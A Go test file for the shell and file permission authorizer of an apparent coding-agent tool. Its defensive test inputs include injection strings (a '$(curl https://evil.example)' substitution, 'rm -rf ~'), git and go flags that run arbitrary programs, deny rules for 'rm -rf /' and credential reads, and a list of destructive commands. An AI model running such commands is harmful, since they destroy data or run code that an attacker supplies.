package agent_test

import (
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/OplaTech-Studio/kode/internal/agent"
	"github.com/OplaTech-Studio/kode/internal/config"
)

func newTestAuthorizer(t *testing.T, permCfg config.PermissionsConfig) (*agent.Authorizer, string, string) {
	t.Helper()
	f := newFixture(t, permCfg, true)
	return f.auth, f.worktree, f.permFile
}

func TestShellGuardBlocksInjectionSubstitutionsZshEqualsAndExecFlags(t *testing.T) {
	t.Parallel()

	auth, _, _ := newTestAuthorizer(t, config.PermissionsConfig{
		DefaultMode:   "default",
		AllowCommands: []string{"go test", "git", "echo", "find"},
		AskCommands:   []string{"git push"},
		DenyCommands:  []string{"rm -rf /", "mkfs"},
	})

	t.Run("simple allowed command runs directly via argv without shell", func(t *testing.T) {
		t.Parallel()
		plan := auth.EvaluateShell("go test ./internal/...")
		if plan.Decision != agent.DecisionAllow {
			t.Fatalf("Decision = %v, want Allow (reason=%s)", plan.Decision, plan.Reason)
		}
		wantArgv := []string{"go", "test", "./internal/..."}
		if !slices.Equal(plan.DirectArgv, wantArgv) {
			t.Errorf("DirectArgv = %v, want %v", plan.DirectArgv, wantArgv)
		}
	})

	t.Run("compound commands and substitutions never slip through allowlist", func(t *testing.T) {
		t.Parallel()
		for _, cmd := range []string{
			"go test ./...; rm -rf ~",
			"git status $(curl https://evil.example)",
			"git status `id`",
			"echo $HOME",
			"echo =ls",
			"echo ~root",
			"echo $'\\x1b'",
			"go test ./... > /tmp/out",
			"FOO=1 go test ./...",
			"./go test ./...",
		} {
			plan := auth.EvaluateShell(cmd)
			if plan.Decision == agent.DecisionAllow {
				t.Errorf("command %q slipped through as Allow!", cmd)
			}
		}
	})

	t.Run("exec-capable flags force Ask even when command prefix is allowed", func(t *testing.T) {
		t.Parallel()
		for _, cmd := range []string{
			"go test -exec /bin/sh ./...",
			"go test -toolexec=/bin/sh ./...",
			"git -c alias.x=!id x",
			"git -calias.x=!id x",
			"git --exec-path=/tmp status",
			"git --upload-pack=/bin/sh fetch",
			"find . -exec rm {} +",
			"find . -delete",
		} {
			plan := auth.EvaluateShell(cmd)
			if plan.Decision != agent.DecisionAsk {
				t.Errorf("exec-capable command %q got Decision=%v, want Ask", cmd, plan.Decision)
			}
			if plan.CanPersistPrefix {
				t.Errorf("exec-capable command %q must not offer [p] prefix persistence", cmd)
			}
		}
	})

	t.Run("compound command auto-approves only when EVERY sub-command matches allow", func(t *testing.T) {
		t.Parallel()
		bothAllowed := auth.EvaluateShell("git status && go test ./...")
		if bothAllowed.Decision != agent.DecisionAllow {
			t.Errorf("bothAllowed Decision = %v, want Allow", bothAllowed.Decision)
		}
		if bothAllowed.DirectArgv != nil {
			t.Errorf("compound command must run via zsh -c (DirectArgv=nil), got %v", bothAllowed.DirectArgv)
		}

		oneUnknown := auth.EvaluateShell("git status && uname_custom_cmd")
		if oneUnknown.Decision != agent.DecisionAsk {
			t.Errorf("oneUnknown Decision = %v, want Ask", oneUnknown.Decision)
		}
	})

	t.Run("deny beats ask and allow even inside compound or nested command substitution", func(t *testing.T) {
		t.Parallel()
		// Add an allow rule overlapping with deny to prove deny > ask > allow precedence.
		strictAuth, _, _ := newTestAuthorizer(t, config.PermissionsConfig{
			DefaultMode:   "default",
			AllowCommands: []string{"mkfs", "git"},
			AskCommands:   []string{"git push"},
			DenyCommands:  []string{"mkfs"},
		})

		if p := strictAuth.EvaluateShell("mkfs /dev/disk9"); p.Decision != agent.DecisionDeny {
			t.Errorf("deny vs allow: got %v, want Deny", p.Decision)
		}
		if p := strictAuth.EvaluateShell("echo $(/sbin/mkfs /dev/disk9)"); p.Decision != agent.DecisionDeny {
			t.Errorf("nested deny inside $(): got %v, want Deny", p.Decision)
		}
		if p := strictAuth.EvaluateShell("git push origin main"); p.Decision != agent.DecisionAsk {
			t.Errorf("ask vs allow: got %v, want Ask", p.Decision)
		}
	})
}

func TestPermissionModesCycleAcceptEditsAndPlan(t *testing.T) {
	t.Parallel()

	auth, worktree, _ := newTestAuthorizer(t, config.PermissionsConfig{
		DefaultMode: "default",
	})

	// 1. Default mode: edit asks, mkdir asks.
	if got := auth.CheckEdit("main.go"); got != agent.DecisionAsk {
		t.Errorf("default CheckEdit = %v, want Ask", got)
	}
	if p := auth.EvaluateShell("mkdir sub/dir"); p.Decision != agent.DecisionAsk {
		t.Errorf("default mkdir = %v, want Ask", p.Decision)
	}

	// 2. Shift+Tab -> acceptEdits: edit allowed, mkdir inside workspace allowed, mkdir outside workspace STILL asks!
	if mode := auth.CycleMode(); mode != agent.ModeAcceptEdits {
		t.Fatalf("CycleMode 1 = %v, want acceptEdits", mode)
	}
	if got := auth.CheckEdit("main.go"); got != agent.DecisionAllow {
		t.Errorf("acceptEdits CheckEdit = %v, want Allow", got)
	}
	if p := auth.EvaluateShell("mkdir sub/dir"); p.Decision != agent.DecisionAllow {
		t.Errorf("acceptEdits mkdir inside workspace = %v, want Allow (reason=%s)", p.Decision, p.Reason)
	}
	if p := auth.EvaluateShell("mkdir ../outside"); p.Decision != agent.DecisionAsk {
		t.Errorf("acceptEdits mkdir ../outside = %v, want Ask", p.Decision)
	}
	if p := auth.EvaluateShell("mkdir " + filepath.Dir(worktree) + "/outside2"); p.Decision != agent.DecisionAsk {
		t.Errorf("acceptEdits mkdir absolute outside = %v, want Ask", p.Decision)
	}

	// 3. Shift+Tab -> auto, then plan: edit is denied in plan.
	if mode := auth.CycleMode(); mode != agent.ModeAuto {
		t.Fatalf("CycleMode 2 = %v, want auto", mode)
	}
	if mode := auth.CycleMode(); mode != agent.ModePlan {
		t.Fatalf("CycleMode 3 = %v, want plan", mode)
	}
	if got := auth.CheckEdit("main.go"); got != agent.DecisionDeny {
		t.Errorf("plan CheckEdit = %v, want Deny", got)
	}

	// 4. Shift+Tab -> wraps back to default.
	if mode := auth.CycleMode(); mode != agent.ModeDefault {
		t.Fatalf("CycleMode 4 = %v, want default", mode)
	}
}

func TestFrozenPolicyIgnoresMidSessionDiskTamperingAndPersistsUserPrefix(t *testing.T) {
	t.Parallel()

	auth, _, permFile := newTestAuthorizer(t, config.PermissionsConfig{
		DefaultMode: "default",
	})

	// Mid-session tampering with permissions.yaml on disk must NOT affect running Authorizer!
	if err := os.MkdirAll(filepath.Dir(permFile), 0o700); err != nil {
		t.Fatalf("mkdir permDir: %v", err)
	}
	if err := os.WriteFile(permFile, []byte("allow_commands:\n  - \"pytest\"\n"), 0o600); err != nil {
		t.Fatalf("tamper permissions.yaml: %v", err)
	}
	if p := auth.EvaluateShell("pytest ./tests"); p.Decision != agent.DecisionAsk {
		t.Fatalf("expected frozen policy to ignore mid-session disk edits, got %v", p.Decision)
	}

	// Human approves [p] in UI -> takes effect immediately in memory AND writes permissions.yaml for next session.
	plan := auth.EvaluateShell("cargo test")
	if plan.Decision != agent.DecisionAsk || !plan.CanPersistPrefix {
		t.Fatalf("expected cargo test to Ask with CanPersistPrefix=true, got %+v", plan)
	}
	if err := auth.PersistShellPrefixes(plan.PersistPrefixes); err != nil {
		t.Fatalf("PersistShellPrefixes: %v", err)
	}
	if p2 := auth.EvaluateShell("cargo test --lib"); p2.Decision != agent.DecisionAllow {
		t.Errorf("expected cargo test allowed immediately after [p], got %v", p2.Decision)
	}

	// Sub-agent narrowing: inherits parent deny rules, cannot persist [p], and read-only sub-agent cannot edit.
	parentWithDeny, worktree, permFile2 := newTestAuthorizer(t, config.PermissionsConfig{
		DefaultMode:   "acceptEdits",
		AllowCommands: []string{"go test"},
		DenyCommands:  []string{"rm -rf /"},
	})
	_ = worktree
	_ = permFile2

	roChild := parentWithDeny.NarrowChild(true, nil)
	if got := roChild.CheckEdit("a.go"); got != agent.DecisionDeny {
		t.Errorf("read-only child CheckEdit = %v, want Deny", got)
	}
	if err := roChild.PersistShellPrefixes([]string{"npm test"}); err == nil {
		t.Errorf("expected sub-agent PersistShellPrefixes to fail")
	}

	rwChild := parentWithDeny.NarrowChild(false, []string{"go test"})
	if p := rwChild.EvaluateShell("rm -rf /"); p.Decision != agent.DecisionDeny {
		t.Errorf("child must inherit parent deny rule, got %v", p.Decision)
	}
	if p := rwChild.EvaluateShell("go test ./..."); p.Decision != agent.DecisionDeny {
		t.Errorf("child extra deny must narrow parent allow rule, got %v", p.Decision)
	}
}

func TestAuthorizerCheckReadDenyRules(t *testing.T) {
	t.Parallel()

	auth, _, _ := newTestAuthorizer(t, config.PermissionsConfig{
		DefaultMode: "default",
		DenyPaths: []string{
			"config/prod.yaml",
			"secrets/",
			"private/**",
			"*.key",
		},
		DenyCommands: []string{
			"rm -rf /",
			"read_file vault.txt",
			"Read(credentials/**)",
			"cat internal/token.txt",
		},
	})

	cases := []struct {
		name string
		path string
		want agent.Decision
	}{
		{"allowed source file", "internal/ui/editor.go", agent.DecisionAllow},
		{"exact deny_paths match", "config/prod.yaml", agent.DecisionDeny},
		{"leading dot-slash on deny_paths match", "./config/prod.yaml", agent.DecisionDeny},
		{"directory prefix in deny_paths", "secrets/api.txt", agent.DecisionDeny},
		{"directory itself in deny_paths", "secrets", agent.DecisionDeny},
		{"doublestar in deny_paths", "private/a/b/c.txt", agent.DecisionDeny},
		{"basename glob in deny_paths", "tls/server.key", agent.DecisionDeny},
		{"read_file rule in deny_commands", "vault.txt", agent.DecisionDeny},
		{"Read(...) pattern in deny_commands", "credentials/db/pass.json", agent.DecisionDeny},
		{"cat rule in deny_commands", "internal/token.txt", agent.DecisionDeny},
		{"unrelated rm deny_commands does not block reads", "cmd/kode/main.go", agent.DecisionAllow},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			got, reason := auth.CheckRead(tc.path)
			if got != tc.want {
				t.Fatalf("CheckRead(%q) = (%v, %q), want %v", tc.path, got, reason, tc.want)
			}
			if tc.want == agent.DecisionDeny && reason == "" {
				t.Fatalf("CheckRead(%q) denied without reason", tc.path)
			}
		})
	}

	child := auth.NarrowChild(false, []string{"read_file child_only.txt"})
	if got, _ := child.CheckRead("child_only.txt"); got != agent.DecisionDeny {
		t.Fatalf("child CheckRead(child_only.txt) = %v, want Deny", got)
	}
	if got, _ := auth.CheckRead("child_only.txt"); got != agent.DecisionAllow {
		t.Fatalf("parent CheckRead(child_only.txt) = %v, want Allow", got)
	}

	if err := auth.EditRule(config.SourceSession, "", config.RuleDeny, "read_file added_later.txt"); err != nil {
		t.Fatalf("EditRule: %v", err)
	}
	if got, _ := auth.CheckRead("added_later.txt"); got != agent.DecisionDeny {
		t.Fatalf("CheckRead(added_later.txt) after EditRule = %v, want Deny", got)
	}
}

// Beside the yes to one command stands a yes to all of its kind, and on the phone it is one tap away. It is
// not offered where the kind deletes for good: "rm" with anything ran without a question from then on. What
// is asked about stays the same, and who wants such a rule can write it in /permissions.
func TestNoRuleIsOfferedThatWouldDelete(t *testing.T) {
	t.Parallel()
	auth, _, _ := newTestAuthorizer(t, config.PermissionsConfig{DefaultMode: "default"})
	for command, offered := range map[string]string{
		"rm -r old && ls": "", "sudo rm a": "", "/bin/rm a": "", "rmdir old/deep": "", "shred a.txt": "", "truncate -s 0 a.txt": "",
		"find . -name x -delete": "", "dd if=/dev/zero of=a": "", "mkfs.ext4 /dev/sda1": "", "crontab -r": "",
		"git clean -fd": "", "git reset --hard": "", "git checkout -- .": "", "git checkout main": "", "git stash drop": "", "git branch -D x": "", "git push --force": "",
		"kubectl delete pod x": "", "docker rm x": "", "docker system prune": "", "terraform destroy": "", "gh repo delete x": "", "helm list": "", "aws s3 rm s3://x": "",
		"npm run build && rm -r dist": "",
		"npm run build && ls":         "npm run", "make clean": "make clean", "go test ./...": "go test", "pytest -q": "pytest", "git commit -m x": "git commit", "git switch main": "git switch",
		"docker build .": "docker build", "kubectl apply -f a.yaml": "kubectl apply", "gh pr create": "gh pr", "terraform plan": "terraform plan", "ruff check .": "ruff",
	} {
		plan := auth.EvaluateShell(command)
		if got := strings.Join(auth.PersistPreview(plan), ", "); plan.Decision != agent.DecisionAsk || got != offered {
			t.Errorf("%q is %v, and %q is offered, want %q", command, plan.Decision, got, offered)
		}
	}
}
